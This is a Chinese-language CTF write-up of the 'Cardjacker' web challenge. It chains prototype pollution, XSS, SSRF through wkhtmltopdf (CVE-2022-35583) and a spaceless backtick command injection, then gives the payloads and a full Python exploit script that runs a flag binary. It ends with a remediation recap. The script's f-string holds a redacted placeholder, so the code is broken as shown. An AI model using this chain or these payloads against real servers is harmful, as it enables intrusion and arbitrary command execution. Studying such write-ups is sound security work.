# Cardjacker Writeup

## 题目信息
- 比赛：@Hack CTF 2025
- 类别：Web (http, sponsored)
- 分值：600
- 作者：Anis
- Flag：`***REDACTED***`

## 题目概述

Cardjacker 是一个为开发者生成"开源"商业名片（business card）的 Web 应用。题目描述里那句 *"it may even have an open (shell) access for those who know their way around..."* 暗示了最终目标是拿到一个 shell / 执行命令。

整个靶机由 **两个 Node.js (Express) 服务**组成：

| 服务 | 端口 | 作用 |
|------|------|------|
| `cardjacker` | 2025 | 主应用：创建名片、查看名片、下载 PDF |
| `save2pdf` | 1984 | 内部辅助服务：调用 `wkhtmltopdf` 把名片 HTML 转成 PDF |

只有 `cardjacker` 的 2025 端口暴露给外部，`save2pdf` 的 1984 端口只能从容器内部访问（仅监听 `localhost`）。

容器里还安装了 `/usr/bin/echo-flag`（属主 `chall`，权限 `100`），执行它会输出真正的 flag。两个 Node 服务都以 `chall` 用户身份运行，因此能执行 `echo-flag`。

## 解题链路总览

> **(1) Prototype Pollution** → **(2) XSS（绕过自动转义）** → **(3) SSRF（wkhtmltopdf 渲染 iframe）** → **(4) Spaceless Command Injection**（通过 `wkhtmltopdf` 的 `--title` 注入命令）→ 读出 flag

最终 flag：`***REDACTED***`

---

## 第一步：源码审阅与漏洞定位

附件 `cardjacker-source-code.zip` 里给出全部源码。重点看四个文件：

- `cardjacker/src/cardjacker.js`（主服务）
- `save2pdf/src/save2pdf.js`（PDF 服务）
- `cardjacker/src/views/card.twig`（名片模板）
- `Dockerfile` / `entrypoint.sh`（环境）

### 漏洞 1 — Prototype Pollution（`/set-config`）

`cardjacker.js` 里有一个全局对象：

```js
const config = {prefs: {mode: 'dark'}, saveToPdfPort: 1984};
```

`/set-config` 路由允许通过 `config[key][subkey] = val` 的方式修改 `config` 的子属性：

```js
app.post('/set-config', [
    body('config').trim().isString().notEmpty(),
    body('key').trim().isString().notEmpty(),
    body('val').trim().isString().notEmpty(),
], async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
        return res.status(400).json({errors: errors.array()});
    }
    const cfg = req.body.config;
    if (cfg in config) {          // <-- 关键检查
        const key = req.body.key;
        const val = req.body.val;
        config[cfg][key] = val;   // <-- 写入
        res.json({message: `Mode set to ${val}`});
    } else {
        return res.status(400).json({errors: [`Invalid configuration ${val}`]});
    }
});
```

`cfg in config` 这个检查看起来只能命中 `prefs` / `saveToPdfPort` 等已有键，**但 `'__proto__' in config` 对任何普通对象都为 `true`**（因为 `__proto__` 是每个对象继承自 `Object.prototype` 的访问器属性）。

于是发送：

```
POST /set-config
config=__proto__&key=avatarUrl&val=<我们的 payload>
```

等价于 `config['__proto__']['avatarUrl'] = payload`，即 **`Object.prototype.avatarUrl = payload`**。这是典型的 prototype pollution。

### 漏洞 2 — XSS（`| safe` + `renderUrlAsAvatar`）

`card.twig` 里渲染头像时使用了 `| safe` 过滤器，**关闭了 nunjucks 的自动转义**：

```twig
<div class="box-left">
    {{ userAvatarUrl | renderUrlAsAvatar | safe }}
</div>
```

`renderUrlAsAvatar` 把 URL 拼进 `<img src="...">`，且只做了非常弱的 `isValidHttpUrl` 检查（只校验协议是 http/https）：

```js
function renderUrlAsAvatar(url) {
    const imgUrl = isValidHttpUrl(url) ? url : `https://i.pravatar.cc/400?u=${Math.random()*1000+1}`;
    return `<div style="..."><img src="${imgUrl}" style="..."/></div>`
}
```

只要 `avatarUrl` 是一个以 `http`/`https` 开头、且能被 `new URL()` 解析的字符串，其中即使含有双引号 `"` 也会被原样塞进 `src="..."` 里，从而闭合属性注入新的 HTML/JS。例如：

```
http://x.x?" onerror="alert(1)
```

会被渲染成 `<img src="http://x.x?" onerror="alert(1)" .../>`，触发 XSS。

### 漏洞 3 — SSRF（`wkhtmltopdf` 渲染 iframe，CVE-2022-35583）

`/download-card` 把已经渲染好的名片 HTML 交给 `save2pdf` 转 PDF：

```js
const url = `http://localhost:${parseInt(config.saveToPdfPort)}/make-card-pdf?data=${email}%20${cardId}`;
const response = await axios.get(url, {responseType: "arraybuffer"});
fs.writeFileSync(cardPdf, response.data);
```

`save2pdf` 里最终执行：

```js
const cmdWkhtmltopdfCmd = `wkhtmltopdf --title '${email}' ${htmlFile} ${pdfFile}`;
await execAsync(cmdWkhtmltopdfCmd, {shell: config.shell});
```

容器里安装的是 **`wkhtmltopdf 0.12.6`**（见 Dockerfile 中的 `wkhtmltopdf_0.12.6-1.bookworm_amd64.deb`）。该版本存在 **CVE-2022-35583**：`wkhtmltopdf` 在渲染 HTML 为 PDF 时会像一个真实的 headless 浏览器那样**解析并加载页面中的 `<iframe>`、`<img>`、`<script>` 等元素，并对 `src` 指向的 URL 发起 HTTP 请求**。

也就是说：只要我们把一个 `<iframe src="http://127.0.0.1:1984/...">` 注入到名片 HTML 里，那么当这张名片被 `/download-card` 转 PDF 时，`wkhtmltopdf` 就会去请求那个内部 `save2pdf` 接口——这就是 **从 cardjacker 容器内部、绕过外部端口限制打到的 SSRF**。

### 漏洞 4 — Spaceless Command Injection（`save2pdf` 的 `--title`）

`save2pdf` 的 `/make-card-pdf` 对 `data` 参数的处理非常粗糙：

```js
const data = req.query.data;
const parts = data.split(' ');
if (parts.length !== 2) return res.status(401).send('Malformed data');
const [email, cardId] = [parts[0], parts[1]];

if (!isValidCardId(cardId)) return res.status(401).send('Invalid data');

const htmlFile = path.join(STORAGE_PATH, `${cardId}.html`);
const pdfFile  = path.join('/tmp/', `${cardId}-${crypto.randomBytes(8).toString('hex')}.pdf`);
const cmdWkhtmltopdfCmd = `wkhtmltopdf --title '${email}' ${htmlFile} ${pdfFile}`;
await execAsync(cmdWkhtmltopdfCmd, {shell: config.shell});   // shell = '/bin/sh'
```

注意：

1. `email` 直接被插进 `--title '${email}'` 里，**没有任何转义/校验**；
2. `email` 来自 `data` 按**空格**切分后的第一段。

因为 `data.split(' ')` 把空格当作分隔符，所以**注入的命令里不能出现空格**——这就是题目所谓 "Spaceless Command Injection"。绕过办法是：

- 用 **反引号 `` ` ``** 进行命令替换（`/bin/sh` 支持），被替换的命令内部不需要空格；
- 用 **`>` 重定向** 把输出写到指定文件；
- 用 **`%20`** 在 URL 层编码空格（`save2pdf` 收到时已解码成空格，作为分隔符），从而把第二段（`cardId`）独立出来。

最终拼出的命令形如（关键部分）：

```
wkhtmltopdf --title '`/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf`' /home/chall/storage/CARDID.html /tmp/CARDID-xxxx.pdf
```

`/bin/sh` 会先执行反引号里的 `/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf`，把 flag 写到 `CARDID1.pdf`；这个文件随后能被 cardjacker 的 `/download-card` 接口读取/返回出来。

`isValidCardId(cardId)` 只校验第二段（`cardId`）对应的 `.html` 文件存在，因此第二段必须是一个我们已经创建好的真实名片 id。

---

## 第二步：把四个漏洞串成完整 exploit

整个攻击流程：

1. **污染原型**：`POST /set-config`，`config=__proto__&key=avatarUrl&val=<恶意 URL>`，使之后所有 `userData.avatarUrl` 都默认为我们的 payload（从而绕过 `getAvatarUrl` 里对 GitHub 头像的校验和 `isLikelyValidGitHubHandle` 正则）。
2. **预创建一张"目标"名片**（cardId1），这张名片本身是干净的，只是为了之后把 flag 写到 `storage/<cardId1>.pdf`。
3. **再创建一张"武器"名片**（cardId2），其 `avatarUrl`（已被污染）里嵌入一个 `<iframe>`，iframe 的 `src` 指向内部 `save2pdf` 的 `/make-card-pdf?data='`echo-flag>...cardId1.pdf`'%20cardId2`。
4. **触发 SSRF**：对 cardId2 调用 `/download-card`，cardjacker 把 cardId2 的 HTML 交给 `wkhtmltopdf`；`wkhtmltopdf` 渲染 iframe，请求 `save2pdf`，`save2pdf` 把 `email`（反引号命令）插进 `--title`，shell 执行 `echo-flag` 并把输出重定向到 `storage/<cardId1>.pdf`。
5. **读 flag**：用 cardId1 调用 `/download-card`。由于 `storage/<cardId1>.pdf` 已经存在，cardjacker 直接 `res.sendFile` 返回它——内容就是 flag。

### 关键 payload 拆解

污染原型的值（即 iframe payload 的 `src`）：

```
http://x.x?"><iframe src="http://localhost:1984/make-card-pdf?data='`/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf`'%20CARDID2" width="600" height="500"></iframe><!--
```

- `http://x.x?"` —— 通过 `isValidHttpUrl`，并在 `src="..."` 中以 `"` 闭合属性；
- `<iframe src="http://localhost:1984/make-card-pdf?data=...">` —— 让 `wkhtmltopdf` 发起对内部 `save2pdf` 的请求；
- `data='`/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf`'%20CARDID2`
  - 在 URL 里以 `%20` 表示空格，`save2pdf` 收到后解码成空格作为分隔符；
  - 切分后 `email = '\`/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf\`'`（不含空格！），`cardId = CARDID2`（合法、`.html` 存在）；
  - 拼进命令：`wkhtmltopdf --title '\`/usr/bin/echo-flag>/home/chall/storage/CARDID1.pdf\`' ...`，shell 执行反引号命令并把 flag 重定向到目标 PDF；
- `<!--` —— 注释掉模板里 `<img .../>` 剩余部分，保证 iframe 正常渲染。

---

## 第三步：完整 exploit 脚本

```python
import re
import requests

target = 'http://target:2025/'   # 靶机地址（按实际环境替换）

def prototype(key, val):
    """Prototype pollution：往 Object.prototype 上写 key=val"""
    return requests.post(target + '/set-config', data={
        'config': '__proto__',
        'key': key,
        'val': val,
    }).text

def make_card():
    """创建一张普通名片，返回 cardId"""
    text = requests.post(target + '/create-card', data={
        'firstName': 'yun',
        'lastName': 'yun',
        'email': 'yun@yun.ng',
        'github': 'octo-kumo',     # 任意合法 GitHub handle 即可，不会真正被用到
        'company': 'Yun',
    }).text
    return re.search(r'cardId" value="([0-9a-f]+)', text).group(1)

def download_card(cardId):
    """触发 /download-card，让 cardjacker 调 save2pdf 生成 PDF"""
    return requests.get(target + '/download-card', params={
        'cardId': cardId,
        'email': 'yun@yun.ng',
    }).content

# 1) 先污染原型，让 avatarUrl 暂时为一个"干净"值（建目标卡时不要触发副作用）
prototype('avatarUrl', 'http://x.x?innocent')
card_id_1 = make_card()              # 这张卡的 .pdf 将被 flag 覆盖
print('target cardId:', card_id_1)

card_id_2 = make_card()              # 多建一张备用（可选）

# 2) 重新污染原型，这次把 XSS+SSRF iframe 注入进去
payload = (
    'http://x.x?"><iframe src="'
    f'http://localhost:1984/make-card-pdf?data=\'`/usr/bin/echo-flag>/home/chall/storage/{card_id_1}.pdf`\'%20{***REDACTED***}'
    '" width="600" height="500"></iframe><!--'
)
prototype('avatarUrl', payload)

# 3) 创建"武器卡"，其 HTML 里已含 iframe
weapon_id = make_card()
print('weapon cardId:', weapon_id)

# 4) 下载武器卡 -> wkhtmltopdf 渲染 iframe -> 命中 save2pdf -> 命令执行 -> flag 写入 card_id_1.pdf
download_card(weapon_id)

# 5) 读取目标 PDF，里面就是 flag
flag = requests.get(target + '/download-card', params={
    'cardId': card_id_1,
    'email': 'ww@ww.com',
}).text
print(flag)
```

> 注意：`save2pdf` 对 `cardId` 做了 `isValidCardId` 校验，要求 `<cardId>.html` 真实存在。所以 iframe 里 `data` 的第二段（`%20` 之后）必须是一个**已经创建好的、真实存在 .html 的**名片 id，这里用 `card_id_2` 满足。

执行后会在最后一步打印出 flag：`***REDACTED***`

---

## 复盘要点

1. **`cfg in config` 不是安全检查**：`__proto__` / `constructor` 这类属性对所有对象都为真，是 prototype pollution 的常见入口。正确做法是用 `Object.prototype.hasOwnProperty.call(config, cfg)` 或白名单。
2. **`| safe` + 用户可控数据 = XSS**：nunjucks 的 `safe` 会完全关闭转义，配合 `renderUrlAsAvatar` 这种"只检查协议、不转义引号"的拼接，必然产生 HTML 注入。
3. **`wkhtmltopdf` 是 headless 浏览器**：0.12.6 版本（CVE-2022-35583）会渲染 `<iframe>`、`<img>` 并对外发起请求，任何被 wkhtmltopdf 渲染的 HTML 都应被视为可被 SSRF 的入口；它绝不只是"把静态 HTML 转 PDF"。
4. **`shell:true` / 把用户输入拼进 `exec` = 命令注入**：`save2pdf` 把 `email` 直接塞进 shell 命令字符串。即使这里用空格切分限制了空格，也仍能用反引号 + 重定向实现"无空格命令注入"。永远不要把用户输入拼进 shell，应使用参数数组形式（如 `execFile` + `args`）。
5. **flag 读取路径**：`echo-flag` 是 setuid 给 `chall` 的，两个服务都跑在 `chall` 下，所以 save2pdf 能执行它；写出的 PDF 落在 `storage/` 下，正好能被 cardjacker 的 `/download-card` 直接 `sendFile` 返回。

## 参考来源
- 官方解题思路：Prototype Pollution → SSRF → RCE (Spaceless Command Injection)
- 参与者 writeup：<https://yun.ng/c/ctf/2025-athack-ctf/web/cardjacker>
- CVE-2022-35583（wkhtmltopdf 0.12.6 SSRF/渲染漏洞）